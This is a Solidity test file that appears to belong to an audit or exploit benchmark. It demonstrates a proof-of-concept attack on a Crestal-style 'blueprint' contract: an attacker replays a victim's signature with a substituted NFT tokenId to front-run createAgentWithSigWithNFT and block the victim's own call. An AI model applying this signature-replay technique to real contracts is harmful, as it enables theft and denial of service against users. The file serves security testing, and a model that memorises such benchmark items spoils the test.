// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L04_r2 is ExhibitHarness {
    MockERC721 private nft;
    address private signer;
    address private attacker;
    bytes private sig;

    string private constant PROPOSAL = "proposal";
    string private constant SERVER = "app.crestal.network";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        (sig, signer) = generateSignature(projectId, PROPOSAL, SERVER);

        nft.mint(signer, 1);
        nft.mint(signer, 2);
        nft.mint(address(0xBEEF), 3);

        attacker = address(0xB0B);
        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
    }

    function _data(uint256 tokenId) private view returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            projectId,
            PROPOSAL,
            address(0),
            SERVER,
            sig,
            tokenId
        );
    }

    function _callWithToken(uint256 tokenId) private returns (bool ok) {
        vm.prank(attacker);
        (ok,) = address(blueprint).call(_data(tokenId));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        _setup();

        assertFalse(_callWithToken(3), "third-party tokenId should revert");
        assertFalse(_callWithToken(999), "nonexistent tokenId should revert");

        vm.prank(attacker);
        bool ok = _bypass("substitutedTokenId", address(blueprint), _data(2));
        assertTrue(ok, "substituted tokenId call failed");

        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "tokenId not consumed");

        vm.expectRevert("projectId already exists");
        vm.prank(signer);
        blueprint.createAgentWithSigWithNFT(
            projectId, PROPOSAL, address(0), SERVER, sig, 1
        );
    }
}
